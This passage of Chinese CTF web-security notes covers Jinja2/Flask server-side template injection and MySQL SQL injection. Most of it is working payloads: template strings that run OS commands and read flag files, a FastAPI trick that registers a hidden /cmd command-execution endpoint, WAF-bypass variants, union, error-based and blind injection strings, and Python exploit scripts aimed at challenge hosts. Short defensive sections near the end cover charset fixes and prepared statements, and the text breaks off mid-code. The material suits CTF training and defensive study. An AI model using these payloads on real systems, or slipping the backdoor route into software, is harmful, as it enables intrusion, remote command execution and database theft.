{{ lipsum|attr('__globals__')|attr('__builtins__')|attr('__import__')('os')|attr('popen')('ls')|attr('read')() }}
```

#### url_for、get_flashed_messages

这是flask内置的两个全局函数，两个都用`__globals__`键

```python
# flask
{{get_flashed_messages.__globals__['os'].popen('whoami').read()}}
{{url_for.__globals__['os'].popen('whoami').read()}}
```

#### bytes

python3新增了bytes类，用于代表字符串，其fromhex()方法可以将十六进制转换为字符串

**payload**

```python
# ""[__class__]
""["".encode().fromhex("5f5f636c6173735f5f").decode()]
```

#### add_api_route()

在 FastAPI 中，`add_api_route` 是一个非常灵活且强大的方法，用于手动向应用程序中添加 API 路由。它提供了对路由行为的更精细控制

**方法签名**

```python
def add_api_route(
    self,
    path: str,
    endpoint: Callable[..., Any],
    *,
    response_model: Any = None,
    status_code: Optional[int] = None,
    tags: Optional[List[str]] = None,
    dependencies: Optional[Sequence[Depends]] = None,
    summary: Optional[str] = None,
    description: Optional[str] = None,
    response_description: str = "Successful Response",
    responses: Optional[Dict[Union[int, str], Dict[str, Any]]] = None,
    deprecated: Optional[bool] = None,
    methods: Optional[List[str]] = None,
    operation_id: Optional[str] = None,
    response_model_include: Optional[Union[SetIntStr, DictIntStrAny]] = None,
    response_model_exclude: Optional[Union[SetIntStr, DictIntStrAny]] = None,
    response_model_by_alias: bool = True,
    response_model_exclude_unset: bool = False,
    response_model_exclude_defaults: bool = False,
    response_model_exclude_none: bool = False,
    include_in_schema: bool = True,
    response_class: Type[Response] = Default(JSONResponse),
    name: Optional[str] = None,
    callbacks: Optional[List[BaseRoute]] = None,
    openapi_extra: Optional[Dict[str, Any]] = None,
    generate_unique_id_function: Callable[[APIRoute], str] = Default(generate_unique_id)
) -> None:
```

**参数说明**

- **path**：路由的路径，比如 `/items`。
- **endpoint**：处理该路由的函数，可以是同步或异步函数。
- **response_model**：定义返回的数据类型，通常是一个 Pydantic 模型，用于数据验证和文档生成功能。
- **status_code**：指定请求成功的 HTTP 状态码，默认值是 `200`。
- **tags**：为路由指定标签，便于在文档中对路由进行分组和组织。
- **dependencies**：定义路由的依赖项，比如身份验证或数据库连接等。
- **summary** 和 **description**：分别用于提供该路由的简要和详细描述，这些信息会显示在自动生成的文档中。
- **response_description**：描述成功的响应内容。
- **responses**：一个字典，可以用来定义更详细的响应信息，包括不同状态码的响应内容。
- **deprecated**：标记该路由是否已被废弃。
- **methods**：允许的 HTTP 请求方法列表，如 `["GET", "POST"]`。如果设置为 `None`，默认仅支持 `GET`。
- **operation_id**：唯一标识符，用于 OpenAPI 文档中标识该操作，通常自动生成。
- **response_model_include** 和 **response_model_exclude**：用于控制返回数据模型中包含或排除的字段。
- **response_model_by_alias**：是否按照模型字段的别名返回数据，默认为 `True`。
- **response_model_exclude_unset**、**response_model_exclude_defaults**、**response_model_exclude_none**：用于控制是否排除未设置的字段、默认值字段和值为 `None` 的字段。
- **include_in_schema**：是否将该路由包含在自动生成的文档中，默认为 `True`。
- **response_class**：指定返回的响应类，默认是 `JSONResponse`。
- **name**：路由的名称，用于在某些情况下如 OpenAPI 文档中标识该路由。
- **callbacks**：可以用来指定回调路由。
- **openapi_extra**：可以为 OpenAPI 文档提供额外的元数据。
- **generate_unique_id_function**：用于生成唯一的操作 ID 的函数。

#### 奇妙的思路1

```
{%print(self.__dict__._TemplateReference__context.keys())%}
```

语句获取已经载入内存中的Flask内置函数

然后可以利用 lipsum

```
{%print(lipsum.__global__['os']['popen']('more /f*').read())%}
```

#### 奇妙的思路2

[第三届黄河流域公安院校网络安全技能挑战赛 web 全解 - LamentXU - 博客园](https://www.cnblogs.com/LAMENTXU/articles/18894779)

写static

创建static目录：

```ini
title=1&author={{g.pop.__globals__.__builtins__['__import__']('os').system('mkdir%20static')}}
```

/details访问。触发。

mv同目录下文件到/static

```ini
title=1&author={{g.pop.__globals__.__builtins__['__import__']('os').system('mv%20*%20./static/LamentLament.txt')}}
```

details查看触发SSTI。访问/static/LamentLament.txt获取flag

### 焚诀

[Marven11/Fenjing: 专为CTF设计的Jinja2 SSTI全自动绕WAF脚本 | A Jinja2 SSTI cracker for bypassing WAF, designed for CTF](https://github.com/Marven11/FenJing)

### 基础例题

**RUST SSTI**

```rust
{%set my_var = get_env(name="FLAG") %}{{my_var}}
```

**[HNCTF 2022 WEEK2]ez_SSTI](https://www.nssctf.cn/problem/2953)**

参数是name，测试得出模板是`jinja2`。

`{{''.__class__.__bases__[0].__subclasses__()}}`

用这个找到`os._wrap_close`类。定位到了`137`

然后

```
{{''.__class__.__bases__[0].__subclasses__()[137].__init__.__globals__}}
```

查找用没有popen函数

发现有

则payload:

```
?name={{''.__class__.__bases__[0].__subclasses__()[137].__init__.__globals__['__builtins__']['eval']('__import__("os").popen("cat flag").read()')}}
```

### 综合绕过

[LitCTF 2025]星愿信箱](https://www.nssctf.cn/problem/6776)

发现成功回显49，证明存在SSTI

之后就正常SSTI：（过滤了cat）(nl也可以)

```python
{%print(g.pop.__globals__.__builtins__.__import__('so'[::-1]).popen('tac /*').read())%}
```

**另解：**

`{%print(self.__dict__._TemplateReference__context.keys())%}`

语句获取已经载入内存中的Flask内置函数

然后可以利用 `lipsum`

`{%print(lipsum.__global__['os']['popen']('more /f*').read())%}`

[巅峰极客 2024 GoldenHornKing](https://www.nssctf.cn/problem/5755)

```python
add_api_route(path='/cmd',endpoint=lambda cmd :__import__('os').popen(cmd).read())

__import__('sys').modules['__main__'].app.add_api_route(path='/cmd',endpoint=lambda cmd :__import__('os').popen(cmd).read())

sleep.__init__.__globals__["__builtins__"]["eval"]("__import__('sys').modules['__main__'].app.add_api_route(path='/cmd',endpoint=lambda cmd :__import__('os').popen(cmd).read())")
```

**CISCN2026 IntraBadge**

这里用的是一个 `|attr` 的绕过，具体可以看半决赛复盘那篇

```py
import requests

TARGET = "http://target:5000"
s = requests.Session()
s.cookies.set("user", "admin")

payload = '{{ avatar_raw_text|attr("__globals__")|attr("__getitem__")("os")|attr("popen")("cat /flag")|attr("read")() }}'

s.post(f"{TARGET}/template", data={"tpl": payload})
resp = s.get(f"{TARGET}/preview")

print(resp.text)
```

## SQL

[SQL 注入 - Hello CTF](https://hello-ctf.com/hc-tags/web/sql-injection/)

[CTFHub题解-技能树-Web-SQL注入(整数型、字符型、报错注入、布尔盲注)【一】 - 0yst3r - 博客园](https://www.cnblogs.com/0yst3r-2046/p/12469632.html)

[CTF中SQL注入常见题型整理_ctf sql-CSDN博客](https://blog.csdn.net/huanghelouzi/article/details/82999684)

[4.1.6. SQL注入小技巧 — Web安全学习笔记 1.0 文档](https://websec.readthedocs.io/zh/latest/vuln/sql/tricks.html)

[深入浅出带你学习宽字节注入宽字节注入是SQL注入中常见的注入方式，利用数据库的编码转换错误来进行注入绕过，本文带大家了解 - 掘金](https://juejin.cn/post/7167647367246643208)

[MySQL提权 - yankun](https://yankun8.github.io/blog/2025/03/28/红队技能/提权/MySQL/note/)

[SQL注入进阶——基于UDF自定义函数的提权技巧 – 法王の小屋](https://lawking.top/2026/01/11/sql注入进阶-基于udf自定义函数的提权技巧/)

- **数字型注入**：将用户输入的数字直接用于 SQL 查询，且未进行适当验证或清理时，可构造恶意数字输入
- **字符型注入**：用户输入的字符型数据（如字符串）被直接拼接到 SQL 语句中，且未进行转义或参数化处理时，可插入特殊字符（如单引号、双引号等）和 SQL 语句片段，篡改原 SQL 语句
- **盲注**：无法直接从数据库报错信息或查询结果中获取数据，而是通过观察应用程序在执行注入 SQL 语句后的响应（如页面加载时间、页面内容变化等）来判断注入是否成功，并逐步推断出数据库中的数据
- **宽字节注入**：某些应用程序在处理字符编码时，会将宽字节字符（如 GBK 编码中的某些字符）转换为窄字节字符（如 UTF-8 编码中的字符）
- **报错注入**：攻击者通过构造特定的 SQL 注入语句，使数据库产生报错，并从报错信息中获取数据库的版本、表名、列名等信息
- **二次注入**：首先将恶意 SQL 代码存储在数据库中，然后通过其他功能（如数据展示、导出等）触发执行
- **堆叠注入**：通过分号（`;`）等分隔符，将多个 SQL 语句堆叠在一起执行
- **约束攻击**：利用 select 与 insert 对长度和空格处理方式不同造成的漏洞

> [!CAUTION]
>
> 假设最大长度限制为 25 我们输入用户名为 admin[20 个空格 ]1, 密码随意。select 检查的时候实际用的是 admin1，这时数据库中是不存在 admin1 的，（假设数据库中已经存在 admin），所以会执行 insert 操作。但由于 select 与 insert 机制不同，insert 会直接截断，插入的是 admin[20 个空格]，由于 SQL 处理字符串的机制，实际插入的就变成了 admin，这样库中就插入了两条 admin

- **文件操作**：利用 SQL 注入进行文件读写操作。
- **UDF 提权**：UDF（用户自定义函数）是数据库中的一种扩展机制，允许用户创建自己的函数。通过 SQL 注入，创建恶意的 UDF，然后利用该 UDF 执行系统命令或进行其他提权操作。
- **WAF Bypass**：对常见的 SQL 注入关键字或者符号进行过滤，需要通过各类特性绕过限制从而实现注入。

### 前言

现在的SQL在比赛中也比较少出现了，或者说2025年我参加的比赛中根本就没出现过，这边就只介绍MySQL

要判断是不是MySQL的数据库，只要看他的报错信息

如果报错信息是：

```
You have an error in your SQL syntax; ... near '' at line 1
```

那么就是MySQL数据库

### 判断注入点

**基于报错**：在输入字段中输入特殊字符（例如，单引号 `'`）可能会触发 SQL 报错

如果应用程序显示详细的报错消息，则可以指示潜在的 SQL 注入点

- 简单字符：`'`, `"`, `;`, `)` 和 `*`
- 编码后的简单字符：`%27`, `%22`, `%23`, `%3B`, `%29` 和 `%2A`
- 多重编码：`%%2727`, `%25%27`
- Unicode 字符：`U+02BA` `U+02B9`
  - MODIFIER LETTER DOUBLE PRIME (`U+02BA` 编码为 `%CA%BA`) 被转换为 `U+0022` QUOTATION MARK (`)
  - MODIFIER LETTER PRIME (`U+02B9` 编码为 `%CA%B9`) 被转换为 `U+0027` APOSTROPHE (`’)

**基于逻辑**：通过输入永真条件（总是成立），可以测试漏洞。例如，将 `admin' OR '1'='1` 输入到用户名字段中，如果系统有漏洞，则可能以管理员身份登录

- 合并字符

  ```
  `+HERP
  '||'DERP
  '+'herp
  ' 'DERP
  '%20'HERP
  '%2B'HERP
  ```
- 逻辑测试

  ```
  ?id=1 or 1=1 -- true
  ?id=1' or 1=1 -- true
  ?id=1" or 1=1 -- true
  ?id=1 and 1=2 -- false
  ```

**基于时间**：输入引发故意延迟的 SQL 命令（例如，使用 MySQL 中的 `SLEEP` 或 `BENCHMARK` 函数）可以帮助识别潜在的注入点。如果应用程序在此类输入后响应时间异常长，则可能存在漏洞

- 时间测试

```
?id=1' and if(1, sleep(5), 3) -- a	延时5秒响应
?id=1' and if(0,sleep(5),3) -- a	正常响应
```

### 常用参数

- `user()`：当前数据库用户
- `database()`：当前数据库名
- `version()`：当前使用的数据库版本
- `@@datadir`：数据库存储数据路径
- `concat()`：联合数据，用于联合两条数据结果。如 `concat(username,0x3a,password)`
- `group_concat()`：和 `concat()` 类似，如 `group_concat(DISTINCT+user,0x3a,password)`，用于把多条数据一次注入出来
- `concat_ws()`：用法类似
- `hex()` 和 `unhex()`：用于 hex 编码解码
- `ASCII()`：返回字符的 ASCII 码值
- `CHAR()`：把整数转换为对应的字符
- `load_file()`：以文本方式读取文件，在 Windows 中，路径设置为 `\\`
- `select xxoo into outfile '路径'`：权限较高时可直接写文件

**判断字段数：**

- `order by 1 #`

**information_schema数据库**

- **schemata**: 保存当前整个服务器所有的数据库信息 库名
- **tables**: 保存当前整个服务器所有的数据表的信息 表名 table_name
- **columns**: 保存当前整个服务器所有的字段信息 字段名
- **group_concat**: 去重
- **concat**: 将两个字段拼接起来(concat(database(),1)，会回显数据名+1)

### 基本命令

获取库名。 `?id=-1' union select 1,2,database()--+`

获取表名。 `?id=-1' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema = database()--+`

爆数据库：`1';show databases;#`

爆表：`1';show tables;#`

爆字段：`1';show columns from (自己填);#`

测试字段数：`1' order by 1 #`

### Bypass

#### 空格绕过

**URL 编码：**

- `%09` .Eg：`?id=1%09and%091=1%09--`
- `%0A` .Eg：`?id=1%0Aand%0A1=1%0A--`
- `%0B` .Eg：`?id=1%0Band%0B1=1%0B--`
- `%0C` .Eg：`?id=1%0Cand%0C1=1%0C--`
- `%0D` .Eg：`?id=1%0Dand%0D1=1%0D--`
- `%A0` .Eg：`?id=1%A0and%A01=1%A0--`
- `%A0` .Eg：`?id=1%A0and%A01=1%A0--`

**IFS：**

`${IFS}`

`$9IFS`

**注释&括号：**

**注释 -1**：`?id=1/*comment*/AND/**/1=1/**/--`

**注释 -2**：`?id=1/*!12345UNION*//*!12345SELECT*/1--`

**括号 -1**：`?id=(1)and(1)=(1)--`

#### 逗号绕过

使用 `OFFSET`、`FROM` 和 `JOIN` 进行绕过。

| BAN | 绕过 |
| --- | --- |
| `LIMIT 0,1` | `LIMIT 1 OFFSET 0` |
| `SUBSTR('SQL',1,1)` | `SUBSTR('SQL' FROM 1 FOR 1)` |
| `SELECT 1,2,3,4` | `UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b JOIN (SELECT 3)c JOIN (SELECT 4)d` |

#### 等号绕过

使用 `LIKE`、`NOT IN`、`IN`、`BETWEEN` 进行绕过

| 绕过 | SQL 示例 |
| --- | --- |
| `LIKE` | `SUBSTRING(VERSION(),1,1)LIKE(5)` |
| `NOT IN` | `SUBSTRING(VERSION(),1,1)NOT IN(4,3)` |
| `IN` | `SUBSTRING(VERSION(),1,1)IN(4,3)` |
| `BETWEEN` | `SUBSTRING(VERSION(),1,1) BETWEEN 3 AND 4` |

#### 大小写绕过

使用大写 / 小写进行绕过。

大写：`AND` 小写：`and` 混合：`aNd`

#### 符号和字母相互代替

| BAN | 绕过方法 |
| --- | --- |
| `AND` | `&&` |
| `OR` | `\ | \ | ` |
| `=` | `LIKE`, `REGEXP`, `BETWEEN` |
| `>` | `NOT BETWEEN 0 AND X` |
| `WHERE` | `HAVING` |

#### 创建表格

```sql
select username,password from (select 'admin' username,'123' password)a where username='admin' and password='123'
```

这部分创建了一个临时的虚拟表，其中包含两列：username 和 password，并且它们的值分别是 ‘admin’ 和 ‘123’，上面的子查询被命名为 a，这意味着整个子查询的结果会被视为一个名为 a 的表

这部分从虚拟表 a 中选择 username 和 password 两列，并且只选择满足条件 username=’admin’ 和 password=’123’ 的记录

综合来看，该 SQL 语句最终返回的结果是：

| username | password |
| --- | --- |
| admin | 123 |

### 联合查询

联合查询条件是：列数要对应，列中类型要对应

**[攻防世界](https://adworld.xctf.org.cn/challenges/list) NewsCenter**

```sql
1' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema = database()#

//news secret_table

1' union select 1,2,group_concat(column_name) from information_schema.columns where table_name = 'secret_table'#

//id f14g

1' union select 1,2,group_concat(fl4g) from secret_table#

// QCTF{sq1_inJec7ion_ezzz}
```

**[BUUCTF在线评测](https://buuoj.cn/challenges#[极客大挑战 2019]BabySQL) Baby SQL（双写绕过）**

**试列数：**`/check.php?username=admin&password=1' ununionion seselectlect 1,2,3%23`（这个URL编码是#）

**爆数据库：**`/check.php?username=admin&password=1' ununionion seselectlect 1,2,group_concat(schema_name)frfromom(infoorrmation_schema.schemata) %23`

**爆表：**`/check.php?username=admin&password=1' ununionion seselectlect 1,2, group_concat(table_name)frfromom(infoorrmation_schema.tables) whwhereere table_schema="ctf" %23`

**查字段名：**`/check.php?username=admin&password=pwd ' ununionion seselectlect 1,2,group_concat(column_name) frfromom (infoorrmation_schema.columns) whwhereere table_name="Flag"%23`

`/check.php?username=admin&password=pwd ' ununionion seselectlect 1,2,group_concat(flag) frfromom(ctf.Flag)%23`

PS：**(双写绕过)**

因为在过滤过程中只进行了一次替换。就是将关键字替换为对应的空

比如 union在程序员处理时被替换为空，那需要我们可以尝试把union改写为 ununionion ，这样红色部分替换为空，则剩下的依然为union还可以结合大小写过滤一起使用

**[BUUCTF在线评测](https://buuoj.cn/challenges#[NewStarCTF 2023 公开赛道]ez_sql) EZ_sql（大小写绕过）**

Exp：

```python
import requests

url = "http://fb159c83-e932-48ed-88af-dbe07ad17a5a.node5.buuoj.cn:81/?id="

#for i in range(1,100):
    #payload = f"TMP0919' Order by {i}%23"
    #res = requests.get(url=url + payload)
    #print(res.text)
    #if("id" not in res.text):
    #    print(f"i = {i}")
    #    break

#payload = "1' uNion Select ((sElect gRoUp_cOnCat(TaBle_nAme) From infOrmation_schema.tables WHeRe Table_schema=Database())),2,3,4,5%23"
#payload = "1' uNion Select ((sElect gRoUp_cOnCat(column_name) From infOrmation_schema.columns WHeRe Table_name='here_is_flag')),2,3,4,5%23"

payload = "1' uNion Select ((sElect gRoUp_cOnCat(flag) From here_is_flag)),2,3,4,5%23"

res = requests.get(url + payload)
print(res.text)
```

### 报错注入

[报错注入是什么？一看你就明白了。报错注入原理+步骤+实战案例-CSDN博客](https://blog.csdn.net/wangyuxiang946/article/details/123416521)

[SQL注入实战之报错注入篇（updatexml extractvalue floor） - 陈子硕 - 博客园](https://www.cnblogs.com/c1047509362/p/12806297.html)

SQL注入分类：

- 回显正常—-> 联合查询 union select
- 回显报错—->
- **Duplicate entry()**
- **extractvalue()**
- **updatexml()**

MySQL提供了一个 **updatexml()** 函数，当第二个参数包含特殊符号时会报错，并将第二个参数的内容显示在报错信息中，在地址栏输入：

`?id=1' and updatexml(1, 0x7e, 3) -- a`

`0x7e` 等价于 `~`

参数2包含特殊符号 `~`，触发数据库报错，并将参数2的内容显示在报错信息中

结合最开始讲的 `concat()`，我们可以将触发报错的字符和我们想要查询的语句拼接在一起：

```sql
?id=1' and updatexml(1, concat(0x7e,version()), 3) -- a
```

参数2内容中的查询结果显示在数据库的报错信息中，并回显到页面

那么页面就会显示 ~ 和 版本号

**局限性**

updatexml() 函数的报错内容长度不能超过32个字符

所以我们可以采用 **limit** 和 **substr()截取字符** 的方法

**limit**

```sql
?id=-1' and updatexml(1,concat(0x7e,(select userfrom mysql.user limit 0,1)),3) -- a
#展示第0条数据

?id=-1' and updatexml(1,concat(0x7e,(select userfrom mysql.user limit 1,1)),3) -- a
#展示第1条数据
```

**substr()**

```sql
?id=-1' and updatexml(1,concat(0x7e,substr((select group_concat(user) from mysql.user), 1 , 31)),3) -- a

#从第一个字符开始截取到第31个字符
```

**步骤总结**

判断是否报错
参数中添加单/双引号，页面报错才可进行下一步

```sql
?id=1' -- a
```

判断报错条件
参数中添加报错函数，检查报错信息是否正常回显

```sql
?id=1' and updatexml(1,'~',3) -- a
```

获取所有数据库

```sql
?id=-1' and updatexml(1,concat('~',substr( (select group_concat(schema_name) from information_schema.schemata), 1 , 31)),3) -- a
```

获取所有表

```sql
?id=1' and updatexml(1,concat('~',substr( (select group_concat(table_name) from information_schema.tables where table_schema = 'security'), 1 , 31)),3) -- a
```

获取所有字段

```sql
?id=1' and updatexml(1,concat('~',substr( (select group_concat(column_name) from information_schema.columns where table_schema = 'security' and table_name = 'users'), 1 , 31)),3) -- a
```

同理：

**extractvalue()**

```sql
- 此函数从目标XML中返回包含所查询值的字符串

语法：
- extractvalue（XML_document，xpath_string）
- 第一个参数：string格式，为XML文档对象的名称
- 第二个参数：xpath_string（xpath格式的字符串）
- select * from test where id=1 and (extractvalue(1,concat(0x7e,(select user()),0x7e)));
- extractvalue使用时当xpath_string格式出现错误，mysql则会爆出xpath语法错误（xpath syntax）
- select user,password from users where user_id=1 and (extractvalue(1,0x7e));
- 由于0x7e就是~不属于xpath语法格式，因此报出xpath语法错误
```

**floor()函数**

`rand()` 可以产生0和1之间的随机数

`floor()`返回小于等于括号内该值的最大整数

`floor (rand(0)*2)` 可以产生两个确定的数，也就是0和1

`group by` 分类汇总

`count（*）` 统计结果的记录数

```
select count(*),floor(rand(0)*2) x from mysql(这里只是个名字) group by x;
```

当count（*）和group by x同时执行时，就会爆出duplicate entry错误

通过 floor 报错的方法来爆数据的本质是 group by 语句的报错。group by 语句报错的原因

是 floor(random(0)*2)的不确定性，即**可能为 0 也可能为 1**

group by key 执行时循环读取数据的每一行，将结果保存于临时表中。读取每一行的 key 时：

如果 key 存在于临时表中，则更新临时表中的数据（更新数据时，不再计算 rand 值）；

如果该 key 不存在于临时表中，则在临时表中插入 key 所在行的数据。（插入数据时，会再计算

rand 值）

如果此时临时表只有 key 为 1 的行不存在 key 为 0 的行，那么数据库要将该条记录插入临

时表，由于是随机数，插时又要计算一下随机值，此时 floor(random(0)*2)结果可能为 1，就

会导致插入时冲突而报错。即检测时和插入时两次计算了随机数的值

实际测试中发现，出现报错，至少要求数据记录为 3 行，记录数超过 3 行一定会报错，2 行

时是不报错的

```sql
判断是否存在报错注入
id=1' union select count(*),floor(rand(0)*2) x from information_schema.schemata group by x#

爆出当前数据库名
id=1' union select count(*),concat(floor(rand(0)*2),database()) x from information_schema.schemata group by x #

爆出表
id=1' union select count(*),concat(floor(rand(0)*2),0x3a,(select concat(table_name) from information_schema.tables where table_schema='dvwa' limit 0,1)) x from information_schema.schemata group by x#
id=1' union select count(*),concat(floor(rand(0)*2),0x3a,(select concat(table_name) from information_schema.tables where table_schema='dvwa' limit 1,1)) x from information_schema.schemata group by x#

爆出字段名
id=1' union select count(*),concat(floor(rand(0)*2),0x3a,(select concat(column_name) from information_schema.columns where table_name='users' and table_schema='dvwa' limit 0,1)) x from information_schema.schemata group by x#
（ 改变limit限定数值，可以得出当前的字段 user_id first_name user password）

爆出user和password
id=1' union select count(*),concat(floor(rand(0)*2),0x3a,(select concat(user,0x3a,password) from dvwa.users limit 0,1)) x from information_schema.schemata group by x#
```

### 布尔盲注

[SQL注入学习——Bool盲注详解 sqli-labs(Less 8)-CSDN博客](https://blog.csdn.net/qq_43531669/article/details/96746687)

[MySQL手注之布尔型盲注详解-腾讯云开发者社区-腾讯云](https://cloud.tencent.com/developer/article/1632161)

**常用函数**

```
database()	  显示数据库名称
left(a,b)	  从左侧截取a的前b位
substr(a,b,c) 从b位置开始，截取字符串a的c长度
mid(a,b,c)    从位置b开始，截取a字符串的c位
length()      返回字符串的长度
Ascii()       将某个字符转换为ascii值
char()        将ASCII码转换为对应的字符
```

基于布尔型SQL盲注即在SQL注入过程中，应用程序仅仅返回`True`（页面）和`False`（页面。

虽然无法根据应用程序的返回页面得到我们需要的信息。但是可以通过构造逻辑判断（比较大小）来得到我们需要的信息

比如比较第一个字符的ASCII码大小是否大于b亦或者小于f这种的，就可以慢慢猜出全部的名字（就是很麻烦）

（所以这里推荐脚本）

先看看手注的步骤

```sql
?id=1'and left(database(),1)>'a'--+

//?id=1' and ascii(substr((database()),1,1)) >80--+ (这个80是ASCII码)
```

假如页面回显是正常的，就说明数据库的第一位是比 a 大的

然后查看第二位

```sql
id=1'and left(database(),2)>'sa'--+

//?id=1' and ascii(substr((database()),2,1)) >80--+
```

以此类推

**猜解表名**

```
?id=1' and left((select table_name from information_schema.tables where table_schema=database() limit x,1),y)=""--+
```

### 时间盲注

![](./images/14.webp)

时间盲注使用的优先级并不高，通常是在联合注入、报错注入、布尔盲注都无法使用时才会考虑使用：

1. 页面没有回显位置（联合注入无法使用）
2. 页面不显示数据库的报错信息（报错注入无法使用）
3. 无论成功还是失败，页面只响应一种结果（布尔盲注无法使用）

**判断是否存在时间盲注**

确定注入点以后，需要判断网页是否存在时间盲注，同时满足以下两种情况时，可以确定存在时间盲注：

```
?id=1' and if(1, sleep(5), 3) -- a	延时5秒响应
?id=1' and if(0,sleep(5),3) -- a	正常响应
```

**第二步：判断长度**

```php
?id=1' and if((length(查询语句) =1), sleep(5), 3) -- a
```

如果页面响应时间超过5秒，说明长度判断正确（sleep(5)
如果页面响应时间不超过5秒（正常响应），说明长度判断错误，继续递增判断长度

(具体时间应该看题目)

**第三步：枚举字符**

利用MySQL的 if() 和 sleep() 判断字符的内容
从查询结果中截取第一个字符，转换成ASCLL码，从32开始判断，递增至126

```
?id=1' and if((ascii(substr(查询语句,1,1)) =1), sleep(5), 3) -- a
```

**脚本**

```python
import requests
import time
url = 'http://eci-2ze6irbn0iiiic2wnub2.cloudeci1.ichunqiu.com/index.html'
flag = ''
for i in range(1,500):
 low = 32
 high = 128
 mid = (low+high)//2
 while(low<high):
     time.sleep(0.2)
     payload = "-1'/**/or/**/(case/**/when(substr((select/**/hex(group_concat(password))/**/from/**/users),{0},1)>'{1}')/**/then/**/randomblob(100000000)/**/else/**/0/**/end)/*".format(i,chr(mid))
#把payload里password换成username打username
     datas = {
        "username":"1",
        "password": payload
     }
     # print(datas)
     start_time=time.time()
     res = requests.post(url=url,data=datas)  #json=data
     end_time=time.time()
     spend_time=end_time-start_time
     if spend_time>=0.4: #这里需要调一下。要先跑几次必会延迟的请求测试一下平均延时。
         low = mid+1
     else:
         high = mid
     mid = (low+high)//2
 if(mid ==32 or mid ==127):
     break
 flag = flag+chr(mid)
 print(flag)
print('\n'+bytes.fromhex(flag).decode('utf-8'))
```

### 二次注入

[【CTF】二次注入原理及实战-CSDN博客](https://blog.csdn.net/hhhhhhhhh85/article/details/121328475)

[SQL注入之二次注入 - FreeBuf网络安全行业门户](https://www.freebuf.com/articles/web/250490.html)

用户向数据库里插入恶意的数据，但在数据被插入到数据库之前，先会对数据进行转义处理，但用户输入的数据的内容肯定是一点不变的存进数据库里，又一般都默认为数据库里的信息都是安全的，查询的时候不会进行处理，所以当用户的恶意数据被web程序调用的时候就有可能触发SQL注入

![](./images/15.webp)

常见的函数`addslashes` 、`get_magic_quotes_gpc`、`mysql_escape_string`、`mysql_real_escape_string`

**例题**：

**[BUUCTF在线评测](https://buuoj.cn/challenges#[CISCN2019 华北赛区 Day1 Web5]CyberPunk) CISCN CyberPunk**

（这题的二次注入不太纯粹）

这边主要是列举关键部分

首先 `?file=php://filter/read=convert.base64-encode/resource=change.php`

看到关键源码：

```php
<?php
#change.php
require_once "config.php";

if(!empty($_POST["user_name"]) && !empty($_POST["address"]) && !empty($_POST["phone"]))
{
    $msg = '';
    $pattern = '/select|insert|update|delete|and|or|join|like|regexp|where|union|into|load_file|outfile/i';
    $user_name = $_POST["user_name"];
    $address = addslashes($_POST["address"]);
    $phone = $_POST["phone"];
    if (preg_match($pattern,$user_name) || preg_match($pattern,$phone)){
        $msg = 'no sql inject!';
    }else{
        $sql = "select * from `user` where `user_name`='{$user_name}' and `phone`='{$phone}'";
        $fetch = $db->query($sql);
    }

    if (isset($fetch) && $fetch->num_rows>0){
        $row = $fetch->fetch_assoc();
        $sql = "update `user` set `address`='".$address."', `old_address`='".$row['address']."' where `user_id`=".$row['user_id'];
        $result = $db->query($sql);
        if(!$result) {
            echo 'error';
            print_r($db->error);
            exit;
        }
        $msg = "订单修改成功";
    } else {
        $msg = "未找到订单!";
    }
}else {
    $msg = "信息不全";
}
?>
```

- **旧字段的使用**： 在更新操作中，`old_address`字段被设置为之前查询到的`address`字段的值，即`$row['address']`。这样，每次更新`address`时，旧的`address`值都会被保存到`old_address`字段中。

所以就可以通过更改地址来进行二次注入

具体表现在：

![](./images/16.webp)

首先先注册（把注入代码放进第一次提交）

然后再更改地址：

![](./images/17.webp)

接着访问刚刚注册完成的订单：

![](./images/18.webp)

这样的话就可以爆出库名了

但是这题的flag在txt里，也算是脑洞题了

```bash
user_name=ez&phone=ez&address=',`address`=(select(load_file("/flag.txt")))#
```

最终结果：

![](./images/19.webp)

### 宽字节注入

发生在编码时，如果用 gbk 编码做开发时，使用了 `set names 'gbk'` 来设定，类似于：

```sql
set
character_set_connection = 'gbk',
character_set_result = 'gbk',
character_set_client = 'gbk';
```

后台在执行了 `set character_set_client = 'gbk';` 之后，MySQL 会认为传过来的数据是 gbk 编码的，然后就会使用 gbk 去解码，而在解码前，`mysql_real_escape` 会被执行，这个函数会在 SQL 危险字符前加上反斜杠来进行转义，比如：

```
单引号 ' → \'
双引号 " → \"
反斜杠 \ → \\
```

但是如果直接使用 `set names 'gbk'` 的话 `real_escape` 是不知道设置的数据的编码的，就会在前面加一个 `\`，此时 Server 拿到数据解码，就会认为提交的字符+`\`是 gbk 的一个字符，从而产生宽字节注入的漏洞

举个例子，现在我们对一个使用 gbk 的数据库进行测试，输入以下命令：

```
index.php?id=%df'
```

经过转移之后变成：

```sql
select * from user where id = '%df\''
```

现在里面变成：

```
%df%5c%27
```

通过GBK解码之后 `%df%5c` 之后变成了一个中文

![](./images/20.webp)

从而达到注入的目的

**那么该如何防御呢？**

- `SET character_set_client = binary` ：可以让MySQL客户端编码强制变为二进制，用原始字节流进行处理，不进行编码/解码转换
- `mysql_set_charset('gbk')`：将编码信息同步绑定到数据库连接中，就不会出现错误编解码的情况
- `PDO预处理`：用指定字符占位，再绑定用户传入的参数，不进行转义，具体可以看下面的 **预编译**

### 预编译

SQL 注入是因为解释器将传入的数据当成命令执行而导致的，预编译是用于解决这个问题的一种方法。和普通的执行流程不同，预编译将一次查询通过两次交互完成，第一次交互发送查询语句的模板，由后端的SQL引擎进行解析为AST或Opcode，第二次交互发送数据，代入 AST 或 Opcode 中执行。因为此时语法解析已经完成，所以不会再出现混淆数据和代码的过程

**MySQL预处理**

```php
<?php
error_reporting(0);
include 'dbConnect.php';
$username = $_GET['username'];
$password = $_GET['password'];
if (isset($_GET['username']) && isset($_GET['password'])) {
    // 预处理
    $template = $mysqli->prepare("SELECT * FROM users WHERE username = ? AND password = ?");
    $template->bind_param("ss", $username, $password);
    $exe = $template->execute();
    if (!$exe){
        die('error');
    }
    $template->store_result();
    $result = $template->num_rows;
    if (!empty($result)) {
        echo '登录成功！';
    } else {
        echo "用户名或密码错误";
    }
}
?>
```

**PDO预处理**

```php
<?php
$name = $_GET['username'];
$passwd = $_GET['password'];

try{
    $conn = new PDO("mysql:host=$serve;dbname=$dbname", $username, $password);
    $conn->setAttribute(PDO::ATTR_EMULATE_PREPARES, false);
    if (isset($_GET['username']) && isset($_GET['password'])) {
        // 预处理
